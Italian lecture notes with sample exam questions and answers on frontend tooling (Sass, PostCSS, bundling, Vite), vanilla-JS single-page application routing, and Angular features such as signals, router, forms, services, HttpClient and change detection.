Il frontend moderno è fatto di molto JavaScript lato client, di decine di librerie e moduli, di transpilazione e downleveling, e di file che devono essere serviti già ottimizzati. È esattamente per questo che esiste il **frontend tooling**: l'insieme di strumenti che supportano gli sviluppatori e automatizzano le fasi di elaborazione del codice frontend, dal pre/post-processing del CSS ai framework CSS, dal bundling alla minificazione, fino al server di sviluppo e alla build di produzione. Senza tooling il codice moderno sarebbe troppo grande e complesso da scrivere e da servire direttamente.

**Domanda tipica:** «Che cos'è il frontend tooling e quali fasi automatizza?» Risposta: è l'insieme di strumenti che automatizzano l'elaborazione del codice frontend; le fasi sono pre-processing CSS (Sass), post-processing (PostCSS), bundling, tree shaking, minificazione, dev server con live reload e build di produzione; la motivazione è che il codice moderno è troppo grande e complesso per essere scritto e servito direttamente; l'esempio è Vite, che copre sia il dev server sia la build.

### I pre-processor e i post-processor CSS

Un **CSS pre-processor** è un compilatore speciale che genera codice CSS a partire da file scritti in una sua sintassi propria, che estende il CSS base con variabili e altro, per ottenere fogli di stile più mantenibili. I più diffusi sono Sass, LESS e Stylus. Un **CSS post-processor**, invece, non scrive CSS nuovo: elabora e trasforma automaticamente fogli di stile già esistenti, e il più diffuso è PostCSS. La differenza è netta: il pre-processor serve a scrivere meglio il CSS, il post-processor a renderlo compatibile e ottimizzato.

**Domanda tipica:** «Differenza tra pre- e post-processor CSS?» Risposta: il pre-processor è un compilatore da una sintassi estesa a CSS (Sass: variabili, nesting, mixins, moduli); il post-processor trasforma CSS già esistente (downleveling, autoprefixing); la motivazione è che il pre-processor serve a scrivere meglio e il post-processor a rendere il codice compatibile e ottimizzato; esempio concreto: Sass compila e poi PostCSS autoprefixa.

Il post-processing di PostCSS copre quattro usi tipici: il **downleveling** (per esempio tradurre `oklch()` in `rgb()` per i browser vecchi), l'**autoprefixing** (aggiungere `-webkit-`, `-o-` dove serve), le **ottimizzazioni** (minificazione, rimozione delle parti inutilizzate) e il supporto a **convenzioni e rilevamento errori**.

### Sass

Sass è «CSS with superpowers», il pre-processor più diffuso, attivo dal 2006; gli altri offrono le stesse funzionalità con sintassi diversa. Si installa con `npm install -g sass` (si ottiene il binario `sass` nel path) e si compila con `sass <input.scss> [output.css]`. Esistono due sintassi: **SCSS** (estensione `.scss`, superset del CSS, la più popolare) e **Indented Syntax** (estensione `.sass`, basata su indentazione come Python, la originale).

**Domanda tipica:** «Quali funzionalità offre Sass rispetto al CSS?» Risposta: variabili, nesting, mixins con parametri, moduli (`@use`), liste e mappe, controllo di flusso (`@if`/`@each`/`@for`/`@while`); le due sintassi sono SCSS e Indented; la motivazione è il riutilizzo e la manutenibilità dei fogli di stile; il limite è che un nesting eccessivo produce CSS troppo specifico.

Le **variabili Sass** permettono il riuso di valori in tutto il foglio: alla compilazione ogni occorrenza è sostituita dal valore.

```css
$font-stack: Helvetica, sans-serif;
$primary-color: #333;
body {
  font: $font-stack;
  color: $primary-color;
}
```

Il **nesting** sono regole annidate che rispecchiano la gerarchia HTML e risultano più leggibili; attenzione: troppo nesting è cattiva pratica perché produce CSS troppo specifico.

```css
.elem {
  color: red;
  span { color: blue; }
}
```

Un **mixin** è un gruppo di dichiarazioni CSS/Sass riutilizzabile, dichiarato con `@mixin nome` e incluso con `@include`; accetta parametri anche con valori predefiniti.

```css
@mixin theme($color: DarkBlue) {
  background: $color;
  color: #fff;
}
```

I **moduli e le partials** funzionano così: `@use 'nomefile'` importa un altro file e si accede ai suoi membri (per esempio `base.$primary-color`); i file il cui nome inizia per `_` sono partials, inclusi solo da altri file, e Sass non genera per loro CSS autonomo. **Liste e mappe** completano il quadro: le liste sono sequenze di valori con separatore coerente (virgole, spazi o slash), le mappe sono coppie `<key>:<value>` con chiavi univoche. Il **controllo di flusso** comprende `@if`/`@else` per stili condizionali, `@each` per iterare su lista o mappa, `@for`/`@while` per i cicli usuali.

```css
@each $sizeName, $sizeMaxWidth in $sizes {
  .hidden-#{$sizeName} { display: none; }
}
```

### I framework CSS

I framework CSS nascono perché si risolvono sempre gli stessi problemi: layout, tipografia coerente, stile di tabelle, liste e componenti, reset degli stili del user agent. I più diffusi sono Bootstrap (il più popolare, nato in Twitter), Tailwind (utility-first), Materialize, Foundation, Bulma e PureCSS. Si usano importando un file CSS, servito da sé oppure via CDN (rapido per il prototyping, ma con implicazioni sulla privacy). La personalizzazione avviene in due modi: ricompilando il framework (molti sono scritti in Sass, e si cambiano le variabili di build come colori, font e dimensioni) oppure con override tramite stili custom.

**Domanda tipica:** «Come si personalizza un framework CSS?» Risposta: si ricompila il framework cambiando le variabili di build (colori, font, dimensioni) se è scritto in Sass; in alternativa si definiscono stili custom che sovrascrivono quelli del framework (override); la motivazione è evitare che il sito assomigli a tutti gli altri costruiti con lo stesso framework; il limite è che l'override può aumentare la specificità e il peso del CSS.

### Bundling, tree shaking e minificazione

Il **bundling** combina più file CSS o JS in un unico file, così il browser esegue meno richieste HTTP. Le richieste aggiuntive introducono latenza e il caching aiuta solo ai caricamenti successivi: il primo caricamento ne paga il costo. Attenzione: l'ordine di concatenazione dei file nel bundle conta. Prima degli ES modules nei browser non c'era modo nativo di scrivere JS modulare, e bundler come Webpack, Rollup e Parcel concatenano i moduli sorgente in forma comprensibile ai browser.

**Domanda tipica:** «Perché si usa il bundling?» Risposta: perché meno richieste HTTP significano meno latenza, soprattutto al primo caricamento (dove il caching non aiuta); il bundler unisce i moduli in un unico file caricabile dal browser; la motivazione è che le app moderne hanno centinaia di moduli; il limite è che l'ordine dei file nel bundle è importante.

Il **tree shaking** è l'eliminazione del codice morto: il bundler analizza import ed export e pota dal bundle tutto il codice non usato, con impatto significativo sulla dimensione del bundle e sulle prestazioni di caricamento. La motivazione è che spesso di un modulo grande serve solo una funzione, e includerlo intero è inefficiente.

**Domanda tipica:** «Cos'è il tree shaking e su cosa si basa?» Risposta: è l'eliminazione del codice morto dal bundle finale; si basa sull'analisi statica di import ed export dei moduli; la motivazione è ridurre la dimensione del bundle e il tempo di caricamento; il limite è che funziona bene con i moduli ES (export statici) e meno con il codice dinamico.

La **minificazione** rimuove gli spazi superflui e accorcia il codice sorgente senza impattarne la funzionalità, ottenendo file «minified». Gli umani hanno bisogno di indentazione e nomi espliciti, i browser no; l'effetto cresce con la dimensione del sorgente. I dati da ricordare: React 18.2.0 passa da ≈ 85 kB a ≈ 25 kB (~70% di compressione); Moment.js 2.29.4 da ≈ 151 kB a ≈ 75 kB (~50%).

**Domanda tipica:** «Cos'è la minificazione e quanto comprime?» Risposta: è la rimozione degli spazi superflui e l'accorciamento dei nomi senza cambiare la funzionalità; l'effetto è maggiore sui file grandi (React ~70%, Moment ~50%); la motivazione è che i browser non hanno bisogno di codice leggibile; il limite è che il codice minificato è illeggibile per umani, quindi va tenuto l'originale per il debug.

### Vite e il filename fingerprinting

**Vite** (si pronuncia «veet») è uno strumento di sviluppo e deployment con due componenti: il development server, con funzionalità avanzate e live reload al cambio dei sorgenti, e il build tool, che genera asset statici altamente ottimizzati per la produzione. Si crea un progetto con `npm create vite@latest` (che chiede nome, framework e variante); gli script in `package.json` sono `dev` (dev server con watch e reload automatico), `build` (`tsc && vite build`, bundle ottimizzato) e `preview` (server statico che serve i file della build).

```json
{
  "scripts": {
    "dev": "vite",
    "build": "tsc && vite build",
    "preview": "vite preview"
  }
}
```

Con Sass si installa il pacchetto `sass` nelle dev dependencies e lo si importa nel file principale (per esempio `main.ts`); Vite lo rileva, lo compila e lo mette in bundle dopo il CSS originale. La build si articola in fasi: analisi delle risorse realmente usate, compilazione (Sass→CSS, TS→JS), bundling (CSS in un file, JS in un file), minificazione, filename fingerprinting e distribuzione in `/dist` con `index.html` aggiornato.

**Domanda tipica:** «Cosa fa Vite in fase di build?» Risposta: analizza le risorse usate, compila Sass/TS, fa bundling e minificazione; applica il filename fingerprinting e sposta tutto in `/dist` aggiornando `index.html`; la motivazione è avere asset piccoli, cache controllata e zero configurazione; il limite è che è solo il lato build: il dev server è l'altra componente.

Il **filename fingerprinting** dà ai bundle nomi come `index-v5kLGx6_.css`, dove la parte finale è un hash del contenuto: il nome cambia a ogni build modificata. Questo evita la cache staleness: con un `index.css` a nome fisso, un browser che ha visitato la pagina poco prima userebbe ancora la vecchia versione in cache.

**Domanda tipica:** «A cosa serve il filename fingerprinting?» Risposta: il nome del file è nome base più hash del contenuto; ogni modifica al contenuto cambia il nome, così il browser scarica subito la nuova versione; la motivazione è che con nomi fissi la cache staleness servirebbe file vecchi dopo il rilascio; il limite è che serve invalidare/aggiornare l'HTML che referenzia i nuovi nomi (Vite lo fa in `index.html`).

## Lezione 26 — Single Page Applications

Nell'approccio **multi-pagina** ogni navigazione verso una pagina diversa causa un full-reload della pagina web; le pagine sono generate sul server (CGI, PHP, Node.js/Express) e una volta raggiunte il browser le trova intrinsecamente statiche. È l'approccio che la SPA supera, aggiornando dinamicamente il contenuto senza reload.

**Domanda tipica:** «Cos'è un'applicazione multi-pagina e come genera le sue pagine?» Risposta: ogni navigazione verso una pagina diversa causa un full-reload; le pagine sono generate sul server (CGI, PHP, Node.js/Express); una volta raggiunte sono intrinsecamente statiche; la motivazione è che è l'approccio che la SPA supera aggiornando dinamicamente il contenuto senza reload.

La **SPA (Single-Page Application)** reagisce all'input dell'utente aggiornando dinamicamente il contenuto della pagina corrente invece di caricare una nuova pagina dal server: l'intera applicazione è caricata nella richiesta iniziale e la pagina non viene mai ricaricata. La complessità del rendering si sposta dal server al client, da thin client a thick client, e si hanno applicazioni JavaScript-intensive. Navigando verso una vista diversa la pagina non si ricarica: i dati sono fetchati da un backend (per esempio REST) e il JS client crea dinamicamente la nuova vista.

**Domanda tipica:** «Definisci una SPA e differenziala da un'app multi-pagina.» Risposta: la SPA è un unico documento, con tutto il codice caricato subito e aggiornamenti dinamici senza reload; il multi-pagina cause full-reload e nuova pagina dal server a ogni navigazione; la motivazione è che in SPA l'interazione è più rapida e simile a un'app desktop, e il server fa solo API; il limite è il primo caricamento più pesante.

Il **client-side routing** è la gestione interamente lato client di navigazione e aggiornamenti delle viste (che in una SPA si chiamano views), senza ricaricare la pagina. Coinvolge tre componenti chiave: il **Router** (mappatura URL↔views), il **view rendering** (meccanismo di rendering delle views) e l'**history management** (la History API per far funzionare back e forward). L'obiettivo è che l'utente interagisca come con un'app multi-pagina, con i pulsanti back/forward funzionanti.

**Domanda tipica:** «Quali sono i componenti del client-side routing?» Risposta: il Router fa la mappatura URL→view; il view rendering decide come si rende la view; l'history management usa la History API per la cronologia e per back/forward; la motivazione è che senza History API i pulsanti back non funzionerebbero in una SPA.

### Una SPA in JavaScript vanilla

Una SPA in vanilla JS è un documento HTML unico con solo un `<div id="app"></div>` vuoto e uno script `main.js`; lo script crea navbar, contenitore principale e footer: navbar e footer non cambiano tra le viste, il contenuto sì.

```html
<body>
  <div id="app"></div>
  <script type="module" src="./src/js/main.js"></script>
</body>
```

Le **rotte** si definiscono come un oggetto indicizzato per path: ogni rotta ha un title (titolo della pagina) e una funzione render che restituisce una stringa HTML (soluzione semplice, che può diventare un template engine).

```js
const routes = {
  "/": { title: "Home", render: home },
  "/about": { title: "About", render: about },
};
```

La **funzione router** cerca la rotta di `location.pathname`; se esiste aggiorna `document.title` e `content.innerHTML = view.render()`. Se nessuna rotta corrisponde, usa `history.replaceState()` con stato vuoto e path `/` e richiama se stessa.

```js
function router() {
  let view = routes[location.pathname];
  if (view) {
    document.title = view.title;
    content.innerHTML = view.render();
  }
}
```

La **gestione della navigazione** marca i link interni alla SPA con l'attributo custom `data-link`; un listener su click fa `preventDefault()`, `history.pushState("", "", href)` e chiama `router()`. Il router è eseguito anche su `popstate` (pulsante back) e su `DOMContentLoaded` (refresh della pagina).

```js
window.addEventListener("click", e => {
  if (e.target.matches("[data-link]")) {
    e.preventDefault();
    history.pushState("", "", e.target.href);
    router();
}});
```

**Domanda tipica:** «Come funziona il client-side routing in una SPA vanilla?» Risposta: le rotte sono una mappa path→{title, render}; il click su un link `[data-link]` fa preventDefault, pushState e router(); popstate e DOMContentLoaded rieseguono il router per back/forward e refresh; la motivazione è che pushState aggiorna l'URL senza reload e popstate ripristina la vista corretta.

### Componenti e vantaggi delle SPA

La decomposizione della UI in **componenti** modulari è il terzo pilastro: ogni componente incapsula una funzionalità, è unico responsabile del rendering della propria UI e del proprio stato interno. Le tre caratteristiche sono modularità (self-contained), incapsulamento (business logic, stato, layout e stili propri) e riusabilità (in più parti dell'app). Dal zero si costruiscono con i Custom Elements: una classe che estende `HTMLElement` più `customElements.define("click-counter", Counter)` porta all'uso `<click-counter>`; il componente gestisce il proprio stato e reagisce ai propri eventi.

**Domanda tipica:** «Perché si decompone la UI in componenti?» Risposta: le viste-monolite diventano difficili da mantenere e riusare; un componente è un'unità self-contained con stato, logica, layout e stili propri; i benefici sono modularità, incapsulamento e riusabilità; l'esempio è `<click-counter>` come Custom Element.

I **vantaggi delle SPA** sono: esperienza utente più dinamica (simile a un'app desktop); caricamento iniziale più lento (scarica l'intera app) ma successivi molto più veloci; carico del server ridotto, perché si fetcha solo il dato richiesto e solo quando serve, senza trasferire ripetutamente interi documenti HTML, con meno carico e meno banda.

Prima della Fetch API (ES6) le richieste di rete usavano **AJAX** (Asynchronous JavaScript And XML) via l'interfaccia `XMLHttpRequest`: si crea l'oggetto, si imposta la callback di completamento, si inizializza con metodo, URL e modalità, si invia. Oggi è sostituito dalla Fetch API ma è ancora comune nei pacchetti.

**Domanda tipica:** «Cos'è AJAX e come si usa XMLHttpRequest?» Risposta: AJAX sono richieste asincrone senza reload di pagina; il flusso è new XMLHttpRequest, callback onreadystatechange/onload, open(metodo, url), send(); oggi è sostituito dalla Fetch API ma è ancora presente nei pacchetti; la motivazione è permettere di fetchare dati REST da una SPA.

Le **sfide delle SPA** (emergendo dalla to-do list da zero in JS puro) sono quattro: state management (tenere stato e UI aggiornati dopo ogni cambio), DOM manipulation (molto boilerplate con la document API), client-side routing (un router elementare non basta: servono rotte parametriche e redirect) e rendering efficiente (ridisegnare l'intera lista a ogni aggiornamento è inefficiente). Un **frontend framework** fornisce soluzioni pronte a queste sfide; include tipicamente tooling per generazione di codice boilerplate e automazione di build/deployment, e offre un modo standardizzato di costruire frontend che facilita il passaggio tra progetti. Esempi: Angular, React, Vue.js, Ember, Svelte.

**Domanda tipica:** «Perché usare un frontend framework invece di JS puro?» Risposta: le sfide (stato, DOM, routing, rendering) sono già risolte dal framework; il tooling copre il boilerplate e la build/deploy automatizzati; la standardizzazione facilita il passaggio tra progetti dello stesso framework; la motivazione è che a mano il codice cresce in boilerplate e difetti.
## Lezione 27 — Angular

Angular è un **frontend framework** nel senso pieno: un insieme predefinito di componenti software, strumenti e best practice che fa da fondazione per lo sviluppo di SPA. È sviluppato da Google, la v2.0 è del 2016 e la v22 (ultimo major) è di giugno 2026; è molto diffuso in Italia e nell'enterprise. Le sue caratteristiche distintive sono: **batteries included** (opinionato e completo: dependency injection, routing inclusi, con meno decision fatigue e coerenza tra progetti), **developer tooling**, **migration support** e **best practices** (imposte dall'inizio, con TypeScript imposto). La CLI si installa con `npm install -g @angular/cli@22`; un progetto nuovo si crea con `ng new angular-app --style=scss --routing --ssr=false`; si esegue con `ng serve`, che genera il bundle, va in watch mode e serve su `http://localhost:4200/`. L'IDE consigliato è VS Code con l'estensione Angular Language Service (opzionale ma raccomandata).

**Domanda tipica:** «Quali sono le caratteristiche distintive di Angular?» Risposta: batteries included, con DI, routing e tooling inclusi, opinionato ma completo; TypeScript imposto e best practice dall'inizio; tooling forte (CLI, migration support); la motivazione è la coerenza tra progetti enterprise e la produttività.

### Componenti, template e signal

I **componenti Angular** sono i mattoni delle app: ogni componente definisce funzione e aspetto di un elemento attraverso stato, business logic ed eventi, layout HTML e stile CSS propri. Un componente può contenere altri componenti, e così l'app è un albero di componenti. technically è una classe TypeScript, standalone di default, annotata con `@Component({ selector, template, styles })`: i metadati specificano layout HTML e stili. Il `selector` decide dove Angular rende il componente: un'istanza per ogni elemento HTML corrispondente (per esempio `<app-root>`). Template e stili esterni si dichiarano con `templateUrl` e `styleUrl` al posto di `template`/`styles`, con percorsi relativi alla classe TS.

```ts
@Component({
  selector: 'app-root',
  template: "<h1>Hello, Angular!</h1>",
  styles: "h1 {color: #570082;}",
})
export class App {}
```

L'**interpolazione** sono espressioni dentro `{{ }}` nei template: vengono valutate e il risultato, convertito in stringa, è reso nel template (per esempio `{{name.toUpperCase()}}`).

```ts
@Component({
  template: "<h1>Hello {{name.toUpperCase()}}!</h1>",
})
export class App {
  name = 'Web Technologies';
}
```

Il **signal** avvolge un valore e notifica ad Angular quando cambia; Angular tiene traccia dei signal letti nei template (utile con OnPush, strategy di default in Angular 22). Si creano con `signal()`, si leggono chiamandoli come funzioni, si modificano con `set()` o `update()`.

```ts
const counter = signal(0);
counter(); // leggi il valore
counter.set(10); // imposta un nuovo valore
counter.update(n => n + 1); // aggiorna il valore
```

**Domanda tipica:** «Come si crea e si aggiorna un signal?» Risposta: `signal(valore iniziale)` crea un signal scrivibile; si legge chiamandolo come funzione e si scrive con `set(nuovo)` o `update(fn)`; Angular traccia i signal letti nei template per la reattività granulare; caso limite: su un computed `set`/`update` danno errore.

La **composizione di componenti** si fa con `ng generate component counter`, che genera template HTML, test, classe TS e file di stili; per usarne uno dentro un altro si importa la classe del figlio e la si aggiunge a `imports` nei metadati del padre, poi si usa il selector nel template (`<app-counter />`).

**Domanda tipica:** «Come si compone un componente dentro un altro in Angular?» Risposta: `ng generate component counter` genera template HTML, test, classe TS e stili; si importa la classe del figlio e la si aggiunge a `imports` nei metadati del padre; si usa il selector nel template (`<app-counter />`); la motivazione è che l'app è un albero di componenti riusabili e incapsulati.

La **gestione degli eventi** usa la sintassi tra parentesi tonde: `<button (click)="increment()">`, dove `increment()` è un metodo del componente. Il **control flow nei template** usa `@if`/`@else` per il rendering condizionale e `@for` per l'iterazione; prima di Angular 17 si usavano le direttive `ngIf`/`ngFor`. `@for` ha la clausola `track` per identificare gli elementi e il blocco `@empty`, renderizzato quando la collezione è vuota.

```html
@for(ts of clickTimestamps(); track ts){
  <li>{{ts}}</li>
} @empty {
  <li>Button has never been clicked!</li>
}
```

**Domanda tipica:** «A cosa serve la clausola track in @for?» Risposta: identifica in modo stabile gli elementi della collezione iterata; consente ad Angular di riusare i nodi DOM invece di ricrearli tutti; senza track si perde l'identità e il rendering è meno efficiente; `@empty` gestisce il caso della collezione vuota.

### Comunicazione padre-figlio: input() e output()

`input()` dichiara un signal read-only fornito dal padre, con valore predefinito opzionale (`readonly buttonText = input("Click me")`); il padre passa i dati impostando una proprietà sull'elemento HTML del figlio. Il **property binding** lega valori di proprietà del DOM o di input di componenti a espressioni del componente, con il nome tra parentesi quadre: `<app-counter [buttonText]="btnMsg"/>`, `<img [src]="imageUrl"/>`. Rimuovendo `[buttonText]` si torna al valore predefinito. Attenzione: l'interpolazione converte il risultato in stringa, quindi per passare oggetti o array come proprietà serve il property binding, non l'interpolazione. Lo schema padre-figlio è diffuso anche in React e Vue (Props).

```ts
export class Counter {
  readonly buttonText = input("Click me");
}
```

```html
<app-counter [buttonText]="btnMsg"/>
<img [src]="imageUrl"/>
```

**Domanda tipica:** «Come comunica un componente padre con un figlio in Angular?» Risposta: il figlio dichiara `input()` (signal read-only, eventuale default) e il padre passa il valore con property binding `[prop]="espressione"`; la motivazione è il signal read-only nel figlio con tracciamento reattivo; il limite è che l'interpolazione non va bene per oggetti o array (diventano stringa).

`output()` è il canale di comunicazione figlio→padre: è una funzione su una proprietà di classe che restituisce un `OutputEmitterRef` (non un signal); il figlio invia eventi con `emit()` (per esempio `counterClickedTenTimes.emit(this.counter())`) e il padre reagisce con un gestore `(counterClickedTenTimes)="addClicks($event)"`.

```ts
readonly counterClickedTenTimes = output<number>();
// nel metodo increment():
if(this.counter() % 10 === 0)
  this.counterClickedTenTimes.emit(this.counter());
```

**Domanda tipica:** «Come comunica un figlio con il padre in Angular?» Risposta: `output<T>()` sul figlio crea un canale che emette un `OutputEmitterRef`; il figlio chiama `emit(valore)`; il padre si abbona con `(evento)="gestore($event)"`; la motivazione è il flusso unidirezionale dei dati con eventi espliciti verso l'alto.

### Angular Router

L'**Angular Router** abilita la navigazione tra le viste interpretando l'URL come istruzione per cambiare la vista; le app create con `ng new --routing` hanno il routing già configurato. Si completa con `RouterOutlet` (che renderizza al proprio posto) e `RouterLink` (link senza reload).

**Domanda tipica:** «Cosa fa l'Angular Router in una SPA?» Risposta: abilita la navigazione tra le viste interpretando l'URL come istruzione per cambiare la vista; le app create con `ng new --routing` hanno il routing già configurato; la motivazione è evitare il full-reload e preservare lo stato dell'app; si completa con RouterOutlet e RouterLink.

Il **setup del Router** è in `main.ts` (entry point): si carica il componente radice con `bootstrapApplication` fornendo la configurazione di `app.config.ts`; `appConfig: ApplicationConfig` usa `provideRouter()`, che riceve le rotte di tipo `Routes` e imposta i provider del Router. `Routes` (in `app.routes.ts`) è un array di Route con `path` (URL), `title` (titolo della pagina HTML) e `component` (componente da rendere). Il **RouterOutlet** analizza l'URL corrente e rende al proprio posto il componente associato al path corrispondente; il template del componente radice contiene navigazione più `<router-outlet></router-outlet>`.

Il **RouterLink** è la direttiva sugli elementi che innescano la navigazione: `<a routerLink="/counter">Counter</a>` carica le viste senza ricaricare la pagina. Un link tradizionale con `href` causa una nuova richiesta HTTP e il reload dell'app, vanificando lo scopo della SPA. Se l'utente inserisce manualmente l'URL, il reload porta comunque il Router a rendere il componente corretto.

**Domanda tipica:** «Perché si usa routerLink invece di href?» Risposta: `href` provoca una richiesta HTTP completa e il reload dell'app, quindi la SPA si riavvia; `routerLink` innesca il Router interno e cambia solo la vista; la motivazione è preservare lo stato dell'app e la velocità della SPA; caso limite: l'URL digitato a mano funziona comunque perché il server serve l'app e il Router rende la vista.

Il **RouterLinkActive** è una direttiva (di `@angular/router`, da aggiungere agli import del componente) che applica classi CSS ai link corrispondenti alla rotta corrente, per evidenzare la pagina attiva; con `[routerLinkActiveOptions]="{exact: true}"` il match sulla rotta radice richiede uguaglianza esatta del path.

## Lezione 28 — Angular Part II

### I tre modi di gestire i form

Angular offre tre approcci ai form. Il **template-driven** definisce le associazioni in modo implicito tramite direttive nel template: la direttiva `[(ngModel)]="pass"` lega il valore del campo a una proprietà del componente; digitando si aggiornano dati e template, e cambiando la proprietà si aggiorna il campo. La notazione `[()]` è la «banana in a box» = two-way binding (property binding e event binding insieme). Il **reactive** definisce le associazioni in modo esplicito nel componente con `FormGroup` e `FormControl`. I **signal forms**, introdotti in Angular 21 e stabili dalla 22, costruiscono il form attorno a un modello dati basato su signal, con accesso reattivo a valori, validazione e stato.

```html
<input id="usr" name="usr" [(ngModel)]="user"/>
<input id="pwd" name="pwd" type="password" [(ngModel)]="pass"/>
```

Nel reactive il form è definito nel componente: `loginForm = new FormGroup({ user: new FormControl(''), pass: new FormControl('') })`, e nel template si collega con `[formGroup]="loginForm"` e i campi con `formControlName`.

```ts
loginForm = new FormGroup({
  user: new FormControl(''),
  pass: new FormControl('')
});
```

Nei signal forms i dati del form sono uno signal scrivibile: `form()` crea la struttura del form dal modello dati, i campi si legano agli elementi HTML con la direttiva `FormField`, e Angular sincronizza automaticamente modello e input. La submission è l'evento `ngSubmit`: `<form [formGroup]="loginForm" (ngSubmit)="onSubmit()">`.

**Domanda tipica:** «Confronta i tre approcci ai form in Angular.» Risposta: il template-driven usa `[(ngModel)]`, con logica nel template, rapido ma meno testabile; il reactive usa `FormGroup`/`FormControl` nel componente, esplicito e testabile; i signal forms usano un modello dati a signal con `form()` e `FormField`, reattivo, stabile da v22; la scelta dipende dalla complessità: template-driven per form semplici, reactive/signal per logica e validazione complesse.

### Servizi e dependency injection

Un **servizio** è una classe che fornisce funzionalità utilizzabili in più parti dell'app, non associata all'esperienza utente: niente template, niente stili, solo logica invocabile quando serve. È ideale per fetching da REST API, logging e validazione. Il principio è che le classi devono fare una cosa sola: i componenti sono responsabili solo dell'esperienza utente (template, stili, logica di mediazione).

**Domanda tipica:** «Quando estrai logica in un servizio invece che tenerla nel componente?» Risposta: il servizio è logica condivisa da più parti dell'app (fetch REST, logging, validazione); il componente resta responsabile solo di template, stili e mediazione; la motivazione è modularità e riusabilità (una cosa sola fatta bene); l'esempio è RestBackendService per le chiamate HTTP.

La **dependency injection** è il pattern con cui Angular rende facile ottenere istanze delle dipendenze (i servizi): separa la costruzione delle dipendenze dal loro uso, con disaccoppiamento. I ruoli sono dependency consumer (il codice che scrivi) e dependency provider (gestito da Angular). `@Injectable` marca una classe come iniettabile; `providedIn: 'root'` la rende disponibile ovunque tramite il root injector. Le dipendenze si ottengono con `inject()` o dichiarandole nei costruttori.

```ts
export class HomePageComponent {
  private calculatorService = inject(CalculatorService);
  sum = this.calculatorService.sum(1234, 4321);
}
```

**Domanda tipica:** «Cos'è la dependency injection in Angular e come si usano @Injectable e inject()?» Risposta: la DI fa fornire ad Angular le istanze delle dipendenze, separando costruzione da uso; `@Injectable({providedIn:'root'})` registra il servizio nel root injector (singleton per tutta l'app); il consumer ottiene la dipendenza con `inject()` o nel costruttore; la motivazione è disaccoppiamento, testabilità e sharing dello stato.

### Route Guard e HttpClient

Un **Route Guard** è una funzione invocata da Angular per determinare se all'utente sono permesse certe operazioni su una rotta: `canActivate`, `canMatch`, `canLoad`, `canDeactivate`. Si specificano come proprietà degli oggetti Route; più guard sulla stessa rotta sono eseguiti in parallelo e l'azione avviene solo se tutti restituiscono true. Si generano con `ng generate guard authorization` (tipo `CanActivate`). La restituzione è `true` (procedi), `false` (blocca) o `UrlTree` (redirect). Attenzione: con più guard il redirect si fa sempre restituendo un `UrlTree`, mai con `Router.navigate()`, perché guard in parallelo che redirectano possono creare race conditions.

**Domanda tipica:** «Cosa sono i Route Guards e cosa possono restituire?» Risposta: sono funzioni che autorizzano o bloccano operazioni su rotte (`canActivate` ecc.); restituiscono true/false/UrlTree (redirect); con più guard in parallelo tutte devono vere; la motivazione è controllare l'accesso alle rotte riservate (per esempio auth).

**HttpClient** è la classe servizio per le richieste HTTP, configurata con `provideHttpClient()` in `app.config.ts`; si istanzia via DI (`inject()` o costruttore) e ha metodi per i vari verbi HTTP. Il default della v22 è la Fetch API; con `withFetch()` si può usare la Fetch API al posto di XMLHttpRequest.

**Domanda tipica:** «Come si configura e si usa HttpClient in Angular?» Risposta: si configura con `provideHttpClient()` in `app.config.ts`; si istanzia via DI (`inject()` o costruttore) e ha metodi per i vari verbi HTTP; il default v22 è la Fetch API e con `withFetch()` si può usare la Fetch API al posto di XMLHttpRequest; la motivazione è avere richieste tipizzate, integrabili con interceptor e Observable.

### Observable e RxJS

Ogni metodo di HttpClient restituisce un **Observable** della libreria RxJS (Reactive Extensions Library for JavaScript), usata da Angular per le operazioni asincrone. La differenza con le Promise è netta: le Promise emettono una sola volta (valore o errore), gli Observable emettono più valori nel tempo, con flessibilità per retry, primo valore parziale e riprovate a intervallo; le Promise restano possibili purché le subscription si chiudano. La reazione avviene via `subscribe` con callback: `next` (valore emesso), `error` (errore), `complete` (fine emissioni). L'argomento del costruttore `Observable` è la funzione eseguita alla subscription, che riceve il subscriber e usa `next`/`error`/`complete`. Tre avvertenze: gli errori sono considerati completamenti, quindi su errore `complete()` non viene chiamato; l'executor è differito, a differenza della Promise (executor immediato alla creazione) la funzione dell'Observable gira solo alla subscription; se `complete()` non è invocato l'Observable continua ad aspettare ed emettere, quindi va chiuso esplicitamente.

```ts
const observable = new Observable<number>((subscriber) => {
  let num = Math.random();
  if (num < 0.5) { subscriber.next(num); subscriber.complete(); }
  else { subscriber.error(new Error(`Unlucky! ${num}`)); }
});
```

**Domanda tipica:** «Perché HttpClient usa Observable invece di Promise?» Risposta: una Promise è un singolo valore o errore emesso una volta, un Observable è un flusso di più valori nel tempo; l'Observable offre retry, valore parziale e riprovate a intervallo; la motivazione è che le richieste HTTP spesso necessitano di queste flessibilità; il limite è che gli Observable vanno annullati o chiusi esplicitamente per evitare leak.

### Interceptor e change detection

Un **interceptor** è un middleware di HttpClient sulle richieste in uscita (come i middleware di Express ma in uscita): è una funzione che riceve la `HttpRequest` corrente e `next` (il passo successivo della catena). Gli usi tipici sono aggiungere header di autenticazione (token JWT), cachare risposte e logging. Si configurano con `withInterceptors([loggingInterceptor, authInterceptor])`.

```ts
function log(req: HttpRequest, next: HttpHandlerFn): Observable {
  console.log(req.url);
  return next(req);
}
```

**Domanda tipica:** «A cosa servono gli interceptor di HttpClient?» Risposta: sono funzioni nella catena delle richieste in uscita (HttpRequest più next); gli usi tipici sono header di auth (JWT/Bearer), caching e logging; la registrazione è via `withInterceptors` in `provideHttpClient`; la motivazione è applicare una logica trasversale uniformemente a tutte le richieste.

Il **change detection** è il meccanismo con cui Angular mantiene il DOM sincronizzato con lo stato dell'app; deve decidere quando eseguire e quali componenti controllare, e controllare solo i componenti rilevanti è la chiave delle prestazioni. Storicamente Zone.js rilevava le operazioni asincrone; da v21 il change detection zoneless è default e si basa su notifiche esplicite: signal aggiornati, eventi del template, modifiche agli input, richieste esplicite. Le due strategie sono **Eager** (componente controllato a ogni traversal) e **OnPush** (aggiornato solo a certe condizioni: nuovi input, signal consumati nel template cambiati; default da Angular 22; permette di saltare i sottoalberi non interessati).

**Domanda tipica:** «Cos'è il change detection e cos'è la strategia OnPush?» Risposta: il change detection è il sincronismo DOM↔stato, con la scelta di quando e quali componenti controllare; Eager controlla sempre, OnPush solo su nuovi input o cambi di signal, saltando i sottoalberi; OnPush è default da v22 e si integra con il zoneless (notifiche esplicite da signal, eventi, input); la motivazione sono le prestazioni, con meno controlli inutili.

